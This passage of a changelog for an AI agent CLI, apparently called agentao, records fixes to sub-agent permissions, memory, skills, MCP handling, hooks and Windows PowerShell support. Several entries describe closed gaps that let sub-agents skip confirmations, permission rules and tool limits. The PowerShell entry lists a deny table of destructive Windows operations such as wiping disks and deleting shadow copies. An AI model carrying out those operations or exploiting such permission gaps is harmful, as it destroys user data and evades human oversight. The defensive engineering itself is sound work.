  hand-edited file surfaced as `json.JSONDecodeError` and the dispatcher
  turned it into `-32603` INTERNAL_ERROR — the server blaming itself for
  something the module docstring says it exists to distinguish. Reachable
  through the timestamp-prefix branch of the selector, which matches on the
  file *stem* and so, unlike the UUID branch, does not skip a file it cannot
  parse. It now catches `(OSError, ValueError)` and answers `-32600`
  INVALID_REQUEST, the same pair `resume_session_on_new` already caught.

- **A sub-agent's compaction no longer writes into the parent's memory
  database.** A sub-agent built its `MemoryManager` from the default, which
  opens `working_directory/.agentao/memory.db` — the same file the CLI factory
  hands the *parent* as its project store. So both writes
  `ContextManager.commit_compaction` makes landed in the parent's database: the
  session summary, stamped with the child's own session id, which
  `get_cross_session_tail()` keeps *because* the id is not the reader's own and
  which then renders into `<memory-stable>` as an earlier session of the
  parent's — no `/clear` needed for that; and the crystallizer's proposals,
  which sat in `memory_review_queue`, where `/memory review approve` promotes
  one into a real memory, over text that is the parent model's task prompt
  rather than anything the user said. A sub-agent is now built with a transient
  store of its own, discarded when it closes. **The read side goes with it,
  deliberately: a sub-agent reads no memories** — no `<memory-stable>` block,
  no recall — where sharing the file used to hand it the parent's project
  memories; it is briefed by its `parent_context` instead — the parent's
  recent *messages*, which carry no memories — and `save_memory`
  still writes through the parent's manager (#260), so it can save a memory it
  will not read back. Restoring reads means a `MemoryManager` child view that
  shares the parent's stores and whose `close()` does not close them. Rows
  already written carry nothing that identifies them as a sub-agent's and are
  left alone: `/clear` and `/memory clear` remove every session summary (and
  every memory) but reach no review item. (#234)

- **Neither memory wipe over-promises while background agents are running.**
  `/clear`'s detached-agent warning now adds that a running sub-agent can still
  save a long-term memory — its `save_memory` writes through the parent's
  manager — so the wipe is true when it runs rather than for as long as those
  agents live, and `/memory clear` says the same thing, because it runs the
  identical `wipe_all_memories` and therefore carries the identical exposure.
  The sentence is one shared constant (`cli/_utils.py ::
  MEMORY_WIPE_RACE_NOTE`) so the two surfaces cannot drift. It is withheld
  where it would be false: `/new` keeps memories, and a `/clear` whose wipe
  *failed* has just said those memories are still there. Nothing else can come
  back: since the fix above, a sub-agent's summaries never leave its own
  store. (#234)

- **A disabled skill can no longer be activated by name.** `/skills disable X`
  hid `X` from the prompt's skill catalogue, from `list_available_skills()` and
  from the `activate_skill` tool's `enum`, but `activate_skill` itself never
  consulted `disabled_skills` — it resolved the name through `available_skills`,
  where `X` was still present, and activated it, putting the whole `SKILL.md`
  body into the system prompt on every later turn. The check now sits in
  `SkillManager.activate_skill`, the one entry the model's tool,
  `/skills activate`, session restore and every sub-agent's inherited catalogue
  all pass through; a disabled skill gets the existing "Unknown skill" error,
  which already lists only the enabled ones — right for the model, where a
  disabled skill simply is not there, and wrong for the person at the prompt,
  since `/skills` lists that very name under "Disabled Skills", so
  `/skills activate` names the state and the one-word remedy instead. Disabling
  already deactivated a skill that was active, so "disabled" was always meant to
  imply "not active" — the activate half was simply missing the check. The
  `enum` was never a backstop: it is advisory, several providers do not enforce
  it, and with *every* skill disabled the key was omitted entirely, widening
  `skill_name` back to a free-form string. `/skills activate X` on a disabled
  skill now fails where it used to be obeyed; run `/skills enable X` first.
  (#266)

- **`/resume` no longer reports a skill it failed to restore as active.** The
  restore loop discarded `activate_skill`'s return value, and the summary line
  printed the *saved* skill list, so a skill disabled since the session was
  saved — refused, as of the fix above — was still announced as active. The
  outcome is now read back: what actually activated is listed, and what did not
  is named with the remedy. (#266)

- **A malformed `disabled_skills` value no longer stops the CLI from
  starting.** `skills_config.json` had its *top level* checked for being a JSON
  object, but the value under `disabled_skills` went straight into `set(...)`:
  `null` or a number raised an uncaught `TypeError` out of
  `SkillManager.__init__` — and so out of `Agentao.__init__`, which builds one —
  and a bare string silently expanded to its **characters**, which hid (and,
  after the fix above, refused to activate) every one-character skill name. The
  value is now required to be an array, with the same warn-and-default the
  surrounding decode and JSON failures use; non-string entries are dropped and
  the rest kept.

- **A cancelled sub-agent is reported as cancelled, not as a failure.** A
  sub-agent stopped while it was *running* settled as `failed` on every
  surface — task record (`status="failed"`, `incomplete_reason="cancelled"`,
  `error="it was cancelled"`), the notification to the parent, the CLI toolbar
  (`✗`), the `/agents` dashboard (counted under "unfinished") and the public
  `SubagentLifecycleEvent` (`phase="failed"`, `error_type="incomplete:cancelled"`)
  — while one cancelled *before it started* settled as `cancelled`. The same
  user action, in two terminal states, decided by timing. Both paths recovered
  the cancelled case from an `except AgentCancelledError` branch that cannot
  run: `runtime/turn.py` absorbs that exception, records `status="cancelled"`
  and returns, so `chat()` never raises it. The terminal state is now derived
  from the run's classification, which is what all three cancel routes have in
  common — `AgentCancelledError`, `KeyboardInterrupt`, and a token cancelled
  mid-stream that lets the turn return normally. **Contract change for hosts:**
  a running cancel now publishes `phase="cancelled"`, where `error_type` is
  `None` by definition, so a host that told cancels from crashes by parsing
  `incomplete:cancelled` out of `error_type` reads the phase instead. The
  record moves in lockstep (`status="cancelled"`, `incomplete_reason=None`) and
  **keeps the partial result and the counters** the run produced —
  `check_background_agent`, `/agent status <id>` and the `/agents` dashboard now
  surface them, where the cancelled branch used to drop the result on the floor.
  The notification still says only that the task was cancelled; read the record
  for the work. Records already on disk are left as they are: a
  `background_tasks.json` written by an earlier version keeps its
  `failed`/`incomplete:cancelled` rows, which `/agents` still renders under
  "unfinished". (#244)

- **agentao's own cancellation markers are no longer handed to the parent LLM
  as the sub-agent's "partial result".** `[Cancelled: <reason>]` and
  `[Interrupted by user]` are harness-authored turn text, like the
  `[LLM API error: …]` and max-iterations notices already on that list, so a
  cancelled sub-agent reported *agentao's* marker as the work it had done. A
  turn cancelled mid-stream returns what the model had actually produced, which
  is real output and is still labelled. Visible now that a cancelled record
  keeps its result. (#244)

- **A sub-agent gets the parent's skills, with activation state of its own.** It
  was built with an empty `SkillManager`, so a skill the parent had discovered —
  or that a plugin registered onto it — was invisible to every sub-agent, and
  `activate_skill` was a tool that could only answer that the skill is unknown.
  Each spawn now builds a `child_view()` of the parent's live manager: the same
  catalogue and disabled set, an empty `active_skills`. Derived rather than
  re-scanned, because a re-scan reproduces neither a plugin's in-memory entries
  (some have no file at all) nor a catalogue a host injected, and would re-run
  the bundled-skill `copytree` once per spawn from background threads. The
  activation stays the child's: a skill a sub-agent turns on does not reach the
  parent's prompt or a sibling's, and the parent's active skills are not
  inherited — the child activates what its own task needs. A sub-agent whose
  definition does not list `activate_skill` (`codebase-investigator`) gets no
  skills block at all, and neither does any agent without that tool: the
  catalogue is an instruction to call it, so `disable_tools` and an
  `enabled_tools` allowlist now drop it too. Active skills still render without
  the tool — `/skills activate` calls the manager directly. Every way the
  derivation can fail lands on an explicit empty manager, never on
  `skill_manager=None`: that spelling means "scan for your own", which is the
  per-spawn discovery and `copytree` this change exists to avoid. `child_view()`
  itself refuses a `copy.copy` that answers with the parent — emptying
  `active_skills` on it would clear the parent's mid-session — and a derived
  view never persists its forked disabled set over the user's
  `skills_config.json`. (#254)

- **`/crystallize` confirms the skill it just wrote.** `SkillManager.reload_skills()`
  returned nothing while its caller read the return value (`count = ...` then
  `if count is not None`), so the success line was unreachable and a skill that
  had been written fine was reported as one agentao could not confirm. It now
  returns the available count, the same number `/skills reload` prints.

- **A sub-agent's `save_memory` now writes where the parent's writes.** Built-ins
  reach a sub-agent as the child's own instances, which is right for the
  filesystem and the shell — both bound to the parent's backends — and took the
  memory manager with it as a side effect. A child's manager is built bare:
  project store only, and never the one a host injected. So a long-term memory a
  sub-agent was asked to save went into a store nothing reads, a `scope="user"`
  request was downgraded to project even when the parent had a user store, and a
  host that injected a `MemoryManager` was not in the loop for anything any
  sub-agent saved. The sub-agent's `save_memory` instance is now pointed at the
  parent's manager at spawn. **Only the write target moves**: the child keeps its
  own manager for its session id, the session summaries its own compaction
  writes, and the stores its `close()` releases — sharing the manager outright
  would mix the child's session into the parent's and close the parent's stores
  the moment the sub-task ended. A rebind that cannot be made leaves
  `save_memory` out of the sub-agent **by name**, like an undeclared host tool;
  absent, the model is told the tool does not exist, which is true, where present
  and unrebound it answers "Saved memory: x" for a write nothing will read. The
  definition's `tools:` list, `disable_tools` and the host-replacement rule all
  still decide who gets the tool at all. (#260)

- **A transient memory store survives being written from another thread.** The
  `:memory:` backing keeps one connection between calls, deliberately — closing
  it would discard the database — and sqlite3 refused to use it from any thread
  but the one that opened it, so the write came back to the model as `Error
  saving memory: SQLite objects created in a thread…`. It now connects with
  `check_same_thread=False` and serialises each `_connect` scope with a lock:
  the statements were always safe (sqlite3 is serialized), but two threads
  inside one connection's implicit transaction are not — whichever leaves first
  commits the other's half-written work. Reachable before this release when a
  batch held more than one tool call, and unconditionally after it for a
  background sub-agent, which writes through its parent's manager from its own
  thread. The file backing was never refused a cross-thread connection — it
  opens a private one per statement — but it is not untouched either, and now
  takes the same lock: Python's sqlite3 opens no transaction for a `SELECT`, so
  `upsert_memory`'s read-then-write is not atomic across two connections, and
  two concurrent saves of the *same key* both read "no row" and the second
  `INSERT` fails the unique index. The lock is process-local, which is the
  scope this change created; two agentao processes on one project `memory.db`
  can still race it. (#260)

- **A scope downgrade with no user store is no longer silent.** A `user`-scope
  write on a `MemoryManager` built without a `user_store=` is still stored as
  `project` — the bare-construction default, and a library embedder needs the
  write to land somewhere — but nothing in the logs distinguished "saved as
  project because you asked" from "saved as project because this manager has no
  user store". An explicit `scope="user"` now warns; an inferred one (`user_` key
  prefix, `preference` / `profile` tag) goes to `agentao.log` at debug, because
  on a project-only manager that is the ordinary case and a warning on most
  writes trains the reader to ignore all of them. Neither line carries the key
  or the value. (#260)

- **Two MCP tool calls in one model response no longer lose one of them.**
  The tool executor runs a batch's calls on parallel threads, and every MCP
  tool of an agent goes through its `McpClientManager`. The manager ran its
  event loop inside whichever caller got there first, so a call arriving
  meanwhile failed with `This event loop is already running` and never reached
  the server. The loop now runs on the manager's own thread and callers submit
  to it, so concurrent MCP calls run at the same time over one session. Two
  calls that fail on the same dropped connection reconnect it once, and when
  that reconnect fails the other call takes its result instead of trying
  again. `disconnect_all()` is now final and bounded. It refuses new calls,
  which raise `McpManagerClosedError`, gives calls in flight 5 seconds by
  default, cancels the rest, then closes every connection and stops the
  thread. The close runs to the end even when the caller waiting on it is
  interrupted, and a second `disconnect_all()` waits for that same close. A
  call whose caller is interrupted (Ctrl+C) is cancelled instead of being left
  running, and a call the close could not stop raises `McpManagerClosedError`
  rather than leaving its caller waiting forever. A call waiting on a
  connection that closes under it reconnects and retries even when the SDK
  never answers it, which mcp 1.x can fail to do when a write to a dead server
  fails, and before 1.30 when three or more requests are pending. (#241)
- **Disconnecting from an MCP server no longer logs "Attempted to exit cancel
  scope in a different task".** The SDK's transports and sessions must be
  closed by the task that opened them, but agentao opened a connection in one
  call and closed it from another. The warning appeared on every close and
  every reconnect, and cleanup still completed only because the SDK happened
  to clean up before raising. Each connection now lives in one owner task that
  opens it, waits, and closes it. (#243)
- **A sub-agent executes only the tools its model is shown.** A sub-agent was
  shown its definition's `tools:` list but executed calls against every tool
  its construction had registered. So `complete_task` always failed with "Tool
  not found", and that error text came back to the parent as the sub-agent's
  finished answer. A tool outside the list still ran: a background
  `codebase-investigator`, described as read-only, could write files. A
  project-defined agent could spawn further sub-agents, and a host tool that
  replaced a built-in fell back to the built-in's default implementation. A
  sub-agent now has one registry for both, holding the tools its parent has
  when it is launched, narrowed to the `tools:` list:
  - built-in tools, as the sub-agent's own instances;
  - MCP tools, as the parent's;
  - `complete_task`.
  It never gets host tools (`extra_tools`, `add_tool`, a bare
  `agent.tools.register`), including one that replaced a built-in, nor agent
  tools or plan tools. That includes a replacement that is an instance of the
  built-in's own class, such as `WebSearchTool(backend="bocha", ...)` under
  `web_search`: the first version of this fix took such a tool for the
  built-in and gave the sub-agent its own default instance, whose searches
  went to DuckDuckGo. A definition whose list names one of them logs a
  warning. A tool the parent disabled, pruned or removed is absent from its
  sub-agents too. (#238, #256)
- **A sub-agent no longer launches MCP servers of its own.** Building a
  sub-agent read `mcp.json` and connected every configured server again. Until
  #242 nothing closed it, so each spawn left its stdio servers running until
  agentao exited. It also ignored the servers a host had given the parent in
  code (`mcp_manager=`, `mcp_registry=`, ACP's `extra_mcp_servers`): a
  sub-agent was shown those tools but could not run them, and launched the
  project's `mcp.json` servers instead. A sub-agent now calls the parent's MCP
  tools over the parent's connections, at the same time as the parent, and
  launches nothing. When the parent closes, a background sub-agent that is
  still running gets `MCP client manager is closed` from its MCP calls.
  A sub-agent is still closed however its run ends, since it holds resources
  of its own: a finished run, an exception, a cancellation, or a failure while
  it is being configured (a malformed user-scope `permissions.json`). A
  background sub-agent is closed only after its outcome is published, and an
  error while closing is logged and never replaces the outcome. (#239)
- **A sub-agent's file and shell tools run where its parent's do.** A
  sub-agent was built without the parent's `filesystem=` and `shell=`, so a
  host that sent file access and commands into a container or a virtual
  filesystem found its sub-agents reading, writing and running commands on the
  local machine. A sub-agent's built-in tools are now bound to the parent's
  backends.
- **A background sub-agent refuses the calls that need confirmation.** It was
  built with no callbacks, which gave it a transport that approves every
  confirmation. So a call its parent would have put to the user ran
  unattended: a web fetch, a shell command outside the safe set, an untrusted
  MCP tool. In one `agentao run` process a foreground sub-agent's confirmation
  came back refused and a background one's approved. It now refuses, and the
  model is told the call was declined. What the permission rules or mode allow
  outright still runs (in `workspace-write`, file writes and safe shell
  commands), and a denial still denies. A foreground sub-agent still asks
  through its parent. For a host with no permission engine this is a
  tightening: its background sub-agents no longer write files, run commands or
  call untrusted MCP tools unless a rule or mode allows it.
- **A sub-agent applies its parent's permission rules and mode.** The
  sub-agent wrapper rebuilt an engine by re-reading `permissions.json` with the
  parent's mode, and handed it only to the tool runner, while the planner that
  makes the decision kept deciding with none. So no sub-agent applied a rule. A
  call the user's rules deny asked the parent instead, and a headless parent
  approved it. Modes did not apply either: in `workspace-write`, a foreground
  sub-agent asked before each file write its parent would have made without
  asking. A sub-agent now decides with a snapshot of its parent's engine, taken
  when it is launched (`PermissionEngine.snapshot()`), so it also carries the
  rules that are in no file: those a host passed to `PermissionEngine(rules=...)`
  and an `agentao run` spec's allow and deny rules. A sub-agent no longer
  re-reads `permissions.json`, which its parent does not re-read either.
- **A call for a tool the runtime does not offer is no longer run as a
  similarly named tool.** *(Superseded later in this same cycle: the guard
  described here narrowed the fuzzy pass, and "A tool name is no longer
  repaired by similarity" under Changed then removed that pass altogether.
  What ships is the removal; this entry records the input classes that were
  found, and the round that only guarded them.)*
  Tool-name repair fell back to fuzzy matching, which
  cannot tell a typo from a different tool: `read_file` and `write_file` are as
  close as a misspelling. A sub-agent not given `read_file` ran `write_file`
  instead, one whose host had replaced `check_background_agent` cancelled the
  task it meant to check, and a parent that disabled `web_fetch` ran
  `web_search`. A name that spells a built-in tool, or any `mcp_` or `agent_`
  name, is now reported as not found when it is not offered. Case, separator
  and `_tool` suffix repairs are unchanged.
- **A declined tool call no longer says the user declined it.** The result the
  model reads was "Tool execution cancelled by user. The user declined to
  execute …", including when a background sub-agent refused the call itself, so
  the parent could tell the user they had refused something they never saw. It
  is now "Tool execution declined: '…' needed approval and was not approved."
- **A sub-agent no longer takes the notifications of background agents
  addressed to the top-level conversation.** Sub-agents are built with their
  parent's `BackgroundTaskStore` so `check_background_agent` and
  `cancel_background_agent` work inside them, but the store's notification
  queue is drained, not read, and every chat loop with a store drained it. A
  background agent that finished while a sub-agent was mid-run reported into
  that sub-agent's history (completed, failed and cancelled alike), and the
  conversation that launched it never heard. Sharing and consuming are now
  separate: the sub-agent wrapper marks every runtime it builds as a
  non-consumer, so only the top-level runtime drains the queue. The store stays
  shared, so both tools keep working, and a sub-agent whose tool list includes
  `check_background_agent` can still poll for a result. The rule holds at any
  depth, although since #238 a sub-agent cannot spawn another. Embedding hosts
  are unaffected: a runtime they construct still drains its own store. Building
  a sub-agent also re-ran the shared store's recovery, which replaced records
  the store already owned with the on-disk snapshot: a background agent that
  settled while that snapshot was being read went back to `running` for good,
  so `/agents` could not delete it and `/clear` counted it as still in flight.
  Recovery now leaves a store's own records alone. (#233)
- **`/clear` and `/new` no longer let a background agent report into the
  conversation they start.** The chat loop drains the background-agent
  notification queue into whatever history exists at the next turn, and
  nothing on the reset path touched that queue — so a task launched before the
  reset appended its result preview, as a `<system-reminder>`, to the first
  turn after it. A notification now belongs to the conversation that launched
  its task: `Agentao.clear_history()` calls the new
  `BackgroundTaskStore.start_new_conversation()`, which drops the queue and
  silences tasks registered before the call. The tasks keep running and their
  records still settle, so `/agents` reports them; both commands now say how
  many are still in flight. Because the cutoff is in `clear_history()`, an
  embedding host that resets through it gets the same behaviour.
  `/sessions resume`, which replaces the history without going through
  `clear_history()`, applies the same cutoff.
- **`/clear` and `/memory clear` no longer report a failed wipe as success.**
  *(The mechanism named below moved one layer down later in this same cycle —
  see `MemoryManager.wipe_all()` under Added. The commands no longer call
  `session_summaries_remain()` themselves; they call `wipe_all()`, which does.
  The behaviour this entry describes is unchanged.)*
  `clear_all_session_summaries()` answers 0 both for "nothing to delete" and
  for a swallowed storage error, and both commands printed success either way.
  A surviving summary is not inert: the cross-session tail puts it back in the
  next prompt. The commands now read the store back
  (`MemoryManager.session_summaries_remain()`) and name what survived. A raise
  from `MemoryManager.clear()` is caught too: it used to abandon `/clear`
  after the history was gone but before the permission mode was restored to
  `workspace-write` and `SessionStart` fired.
- **The docs said `/clear` keeps session summaries.** It deletes all of them;
  `docs/guides/memory-management.md` is corrected, and the quickstart and skills
  guide now list `/new` and say that `/clear` removes every memory.

---

## [0.4.23] — 2026-09-11

### Added

- **A `/goal` run now stops when it stops making progress.** The time and turn
  budgets bound how much a goal may *do*; nothing bounded how long it could do
  *nothing*, and `--unbounded` (or the documented `default_max_turns: 0`) left
  it with no bound at all. Three consecutive continuation turns that produce no
  answer (`no_output` / `reasoning_only`) and call no tools, or that fail at the
  provider (`llm_error`), now mark the goal `blocked`; any answer or tool call
  resets the streak, as does a turn the harness halted at a ceiling
  (`max_iterations`, `doom_loop`, `length_truncated`, `hook_stop`), which did
  work and is not idle. The guard reads `agent.last_turn.incomplete_reason`,
  which the runtime already computed — an emptiness check on the returned text
  could never have worked, because an empty answer is replaced by a placeholder
  before it reaches the caller. `llm_error` deliberately ignores the turn's tool
  count: that count accumulates across a turn's *iterations*, so one tool call
  made before a provider started failing would otherwise reset the streak on
  every later turn and the loop would spin on a dead provider forever. Purely
  host-side; the harness is untouched.

### Fixed

- **`/replays show` reported no rule count for half the hook events, and
  coloured a refusal as if it had succeeded.** The summary line read
  `rule_count`, but `PreToolUse`, `Stop` and `PreCompact` send
  `matched_rule_count` — there is no matched count in hand where the other
  three emit — so those three rendered `rules=None` while the event carried
  the number all along. The outcome colour map covered three of the ten
  outcomes the six emit sites actually produce, so a `PreToolUse` `deny` and a
  `PreCompact` `cancel` both rendered green, which is the colour the renderer
  uses for "nothing happened". Both renderers now share one definition of each.

- **A hook's notice now actually reaches the user.** Four of the eight hook
  events are dispatched by a caller that owns an output and consumed its return
  value; the other notice-producing events are dispatched inside the chat loop
  (`UserPromptSubmit`, `Stop`), inside a tool worker (`PostToolUse*`) and inside
  the compaction coordinator (`SessionStart(source="compact")`), none of which
  owns a surface. Their notices rode `PLUGIN_HOOK_FIRED.user_notices`, a field
  no first-party surface read — so a `systemMessage`, an exit-2 stderr line or a
  profile field diagnostic from any of them was computed, capped, stored and
  dropped. All three surfaces now consume it: the interactive CLI prints it
  through the same escaped renderer the lifecycle notices use, `agentao run`
  folds it into `RunResult.warnings` beside the lifecycle notices it already
  carried, and ACP maps it onto the same `agent_message_chunk` the direct
  notice writer produces, so a client cannot tell the two paths apart. `Stop`'s
  `systemMessage` joins that field gated on contract — under
  `claude-code@profile-1` it goes to the user and only the user, as the
  reference says it is for, while `agentao-v1` keeps its documented double-write
  into the model's context and surfaces nothing.

- **A hook's user-notice can no longer break the CLI through Rich markup.**
  `SessionStart` / `SessionEnd` notices are a hook's stderr — arbitrary command
  output — and were interpolated raw into a Rich markup string. Neither failure
  needed a control byte: `[black on black]` rendered the notice invisible, and
  an unmatched closing tag such as `[/oops]` raised `MarkupError` out of the
  dispatch, which at `SessionStart` escaped into the fatal-error handler so the
  CLI refused to start, and at `/exit` was swallowed so the command stopped
  exiting. Notices now go through the same strip-plus-escape pairing
  `cli/transport.py::_display` uses for model-authored text.

- **A corrupt session file no longer takes down `/sessions list` or
  `agentao --resume`.** A file that is valid JSON but not an object (`[]`,
  `null`, a bare string) parsed fine and then raised `AttributeError` on
  `data.get`, which every corrupt-file handler in the session store was written
  to miss. `load_session_record` now raises `ValueError` for that case — the
  same type `json.JSONDecodeError` already raised, so existing handlers cover
  it — and `list_sessions`, `_resolve_session_file` and `delete_session` skip
  documents of the wrong shape instead of raising out of the scan.

- **`SessionStart` now fires with `source: "compact"` after a full
  compaction.** Scope is deliberately narrow and is agentao's own choice: a
  **successful** **full** compaction only — manual `/compact`, the automatic
  threshold tier, and the first API-overflow rung, once each. `microcompact`
  runs on most iterations inside its band and `minimal_history` is the overflow
  ladder's last rung; neither rebuilds the session, and firing there would
  re-inject the same context repeatedly on the one path where the request is
  already too large. That is also why this is not wired to
  `CONTEXT_COMPRESSED`, which is not gated by compaction kind. A cancelled,
  failed, or skipped compaction fires nothing. The dispatch sits between the
  history replacement and the assembly of the next request's message snapshot,
  because that snapshot is what the caller sends next and the overflow rungs
  retry with it immediately — so a hook's `additionalContext` is in the very
  request the compaction was performed for, and is counted in its token
  estimate. The session id does not change, no `SessionEnd` is emitted, and no
  replay or memory-session boundary is crossed. A hook failure cannot undo a
  compaction that already succeeded.

- **`SessionStart` and `SessionEnd` hooks now fire over ACP.** ACP was the one
  surface of three that dispatched neither, with no doc, comment, or test
  behind the divergence. It is not three more dispatch calls: ACP holds several
  sessions at once, a client supplies its own id on `session/load` and can
  pipeline a prompt behind it, and a startup `--resume` turns the first
  `session/new` into a resume. So `SessionStart` runs in a `before_publish`
  callback on session registration — **after** the duplicate check, so a load
  about to be rejected runs no user commands, and **before** the session is
  published, so no prompt can start a turn in front of the context a hook
  injected; it fires after history is restored, or the restore would discard
  that context. `SessionEnd` follows the real close path with `reason: "other"`,
  behind the idempotence guard so a double close dispatches once: creating or
  loading a session ends nothing, and a cancelled turn is not a session ending.
  `session/new` reports `startup`, `session/load` and a successful startup
  resume report `resume`, and a startup resume that finds nothing and falls back
  to a new session reports `startup` — the value follows what happened, not
  which method was called. A failed load, a duplicate load, and a cancelled turn
  dispatch nothing. Hook user notices (exit 2, which on these two events is the
  only user channel) arrive as a `session/update` chunk, best-effort. The
  terminal-independent dispatch moved to `agentao/plugins/hooks/lifecycle.py`,
  which is how ACP reaches it without importing the CLI; the CLI's two helpers
  are now thin aliases and keep their printing.

- **`SessionStart` and `SessionEnd` hooks now report why the session started or
  ended.** Both payloads shipped a constant — always `source: "startup"` and
  always `reason: "other"` — even though the adapter had taken the value as an
  argument since the profile landed and no call site ever passed one. A profile
  hook matcher on these two events is compared against exactly those fields
  (measured against a real `claude` 2.1.251, `docs/reference/hooks-probe-2.1.251.md`
  §G6), so every rule written `matcher: "resume"` / `"clear"` / `"logout"` was
  silently dead, and the one rule written `matcher: "startup"` fired on `/clear`
  too. `/clear` and `/new` now report `clear` on both events,
  interactive exit reports `prompt_input_exit`, `agentao run` keeps `other` as
  upstream's own value for an unnamed cause, and both resume paths report
  `resume`. `/sessions resume` previously dispatched **neither** event; it now
  dispatches both, hooks only, carrying the outgoing session id on the end event
  and the incoming one on the start. A startup `agentao --resume` leaves a
  one-shot marker for the single dispatch `run_loop` already makes rather than
  adding its own, which is what keeps that path at one `SessionStart` instead of
  `resume` followed by `startup`; the marker is set only on a successful load,
  so a failed startup resume still reports `startup` for the real new session
  that begins anyway. A corrupt session file no longer escapes as a fatal error
  that prevents `--resume` from starting the CLI at all, and an interactive
  resume no longer skips the memory-session archive, which had left the
  abandoned conversation's summaries bound to the resumed session. The values
  agentao emits are now enumerated in `docs/reference/configuration.md` §11.
  This entry originally closed by saying that `compact` is never emitted and
  that ACP dispatches neither event; both were true of this change and are
  **superseded by the two entries above**, which were reviewed and landed
  separately in the same cycle. `fork` is still never emitted — agentao has no
  thread fork. Design and the recorded gaps:
  `docs/design/session-lifecycle-source-vs-codex.md`.

- **The overflow ladder's last rung no longer hands the provider an orphaned
  tool result.** Rung 2 (`minimal_history`) kept the newest two messages by a
  blind tail slice. Overflow is normally detected on the request *after* a
  batch of tool results was appended, so that tail is routinely two results
  whose `tool_calls` sat one message further back — a shape strict APIs reject
  outright. The rung runs only after the provider has already refused the
  request twice, so the malformed retry spent the turn's last attempt on a 400
  that was no longer even a context-length error, and the ladder built to save
  the turn ended it instead. The boundary is now repaired the way the
  summarizing path has always repaired its own (`_find_split_index`): leading
  results are dropped when a valid window survives without them, and otherwise
  the window steps back to the assistant message that made the calls, which
  re-admits that exchange's results for free. `messages_to_keep` on the
  `CompactionDecisionContext` — the count a `compaction_controller` approves
  or cancels against — now reports what the cut will actually keep rather than
  the nominal `keep_tail`, so a host approving the cut is shown the cut. (The
  `PreCompact` hook payload carries no such field, and is dispatched before
  the transform besides.)

- **The last rung now stands down instead of reporting a compaction it did not
  perform.** A flat tail slice always shed something, so `success` used to
  imply history changed. A repaired boundary does not: the smallest *valid*
  window can be the whole history, which is what one assistant message and a
  large batch of its results produces — the likeliest shape at this rung. It
  can also be nothing at all, and it can be unfixable, when a call's result
  was never appended and no window answers its own calls. All three now gate
  to `skipped` alongside the existing no-target microcompact gate, so no
  `CONTEXT_COMPRESSED` fires with `pre == post` and the token anchor is not
  dropped for a rewrite that did not happen. The runner treats every
  non-success at this rung the way it already treated a cancel: it returns the
  provider's own context-length error rather than spending the turn's last
  attempt on the request that just failed.

---

## [0.4.22] — 2026-09-07

### Added

- **PowerShell on Windows, opt-in.** On Windows, `run_shell_command` has
  always gone straight to `%COMSPEC% /c` with a command floor written for POSIX
  syntax. Put `"shell": {"dialect": "powershell"}` in the **user-level**
  `permissions.json` and agentao finds `pwsh.exe` (else `powershell.exe`),
  launches it directly, and reads the command with PowerShell's own grammar.
  `{"path": …, "dialect": …}` pins a specific interpreter instead. **The
  Windows default is unchanged** — nothing configured still means
  `%COMSPEC% /c`, the same environment and the same floor.

  Four things worth knowing. The interpreter is found by walking known install
  locations and the absolute directories of `PATH`, never `shutil.which`: on
  Windows that function prepends the *current directory* to the search and
  cannot be told not to, so a checkout containing a file named `pwsh.exe`
  would be what agentao starts. The command travels as `-EncodedCommand`
  base64 of UTF-16LE, so quotes, backslashes, percent signs and newlines
  survive with no layer in between having to agree about escaping. A fixed
  trailer turns the last statement's outcome into an exit code — a native
  command's own non-zero code is preserved, a cmdlet that only wrote an error
  gives 1 — because a bare `exit $LASTEXITCODE` reports a stale 0 for the
  second case, which is a failing command reported as success. And Windows
  PowerShell 5.1 wraps a redirected error stream in CLIXML, which is unwrapped
  by bounded text extraction rather than by an XML parser: the stream comes
  from a subprocess running model-written code, and the standard library's
  parser expands internal entities.

  **The command floor.** Its dialect-independent half runs on every dialect,
  always, so nothing it refuses today is allowed on the PowerShell path. A
  table of Windows irrecoverable classes runs in addition — formatting a
  volume, clearing a disk, deleting shadow copies, disabling BitLocker, a
  recursive `Remove-Item` on a drive root — reading PowerShell's built-in
  aliases (`rm`, `ri`, `del`, `rd`, …) and abbreviated parameters (`-r` for
  `-Recurse`), because a table written in canonical names alone refuses one
  spelling of six while reading as coverage. Windows' default cmd path
  deliberately keeps running only the dialect-independent half.

- **A Windows CI job** — Python 3.10 and 3.12, the full suite. This repository
  had never run its tests on Windows; the first run to reach the whole suite
  failed 155 of them on 3.10 and 162 on 3.12, with 13 collection errors on top.
  Six were product defects, and none of them is a "Windows bug": each is
  something
  POSIX absorbs quietly and Windows bills for. A later run over the PowerShell
  work found a seventh — a background command that returned a process id and
  ran nothing — and two Windows PowerShell 5.1 behaviours that are documented
  rather than worked around. All of them are listed under Fixed and Changed.

### Changed

- **Two Windows PowerShell 5.1 encoding defaults are documented rather than
  overridden.** Cmdlets that write files default to the system ANSI code page
  there, so `Set-Content -Value '中文'` writes `??` while PowerShell 7 writes
  the characters. The prelude sets the two *stream* encodings and stops:
  changing a cmdlet's default would change what a user's command means, and
  5.1's own `utf8` is UTF-8 *with* a BOM. The reference now says to name the
  encoding when it matters.

- **Windows PowerShell 5.1 puts a UTF-8 BOM into a native command's stdin, and
  nothing here can stop it.** Five prelude variants were measured on a Windows
  runner — the shipped one, `$OutputEncoding` alone, the console assignment
  first, the static `[Text.Encoding]::UTF8`, and no prelude at all. Windows
  PowerShell 5.1 emitted the mark in all five; PowerShell 7 in none. So it is
  5.1's behaviour rather than the wrapper's, and it is documented rather than
  chased. The same measurement confirms the prelude is load-bearing: without
  it, 5.1 sent `GOT:\ufeff??` and the Chinese characters were gone.

- **The `[full]` dependency baseline is compared by name, not by version.**
  `tests/data/full_extras_baseline.txt` was a `pip freeze` — 59 pinned versions
  — and `pyproject.toml` declares floors, so every upstream release of anything
  in the closure failed the test with nothing wrong in-tree. The churn was not
  harmless: this refresh found 26 version bumps and, buried among them, the one
  thing the test exists to catch — `distro` and `tqdm` left the closure when
  `openai` went 2.x to 3.x and dropped them. The file now holds PEP 503 names,
  and the failure message says what appeared or disappeared. A supported
  version *range* is still asserted where it belongs: in the metadata
  (`mcp>=1.26.0,<3`) and in the mcp-compat job that installs both majors.

- **The shell-resolution design shipped in this cycle was replaced before
  release.** An earlier unreleased iteration resolved the interpreter by
  identity: attested images, a trusted-root chain over every ancestor
  directory, a closed child environment, a per-command effect analysis. It was
  never released, and it is gone. The measurement that ended it: on an elevated
  Windows token the trust predicate — can the token the child runs as replace
  this image, or any directory above it — is true of everything, so the trusted
  set is empty, the ladder runs empty, and every shell call is denied. Running
  elevated is common on Windows. What replaces it is the opt-in above.

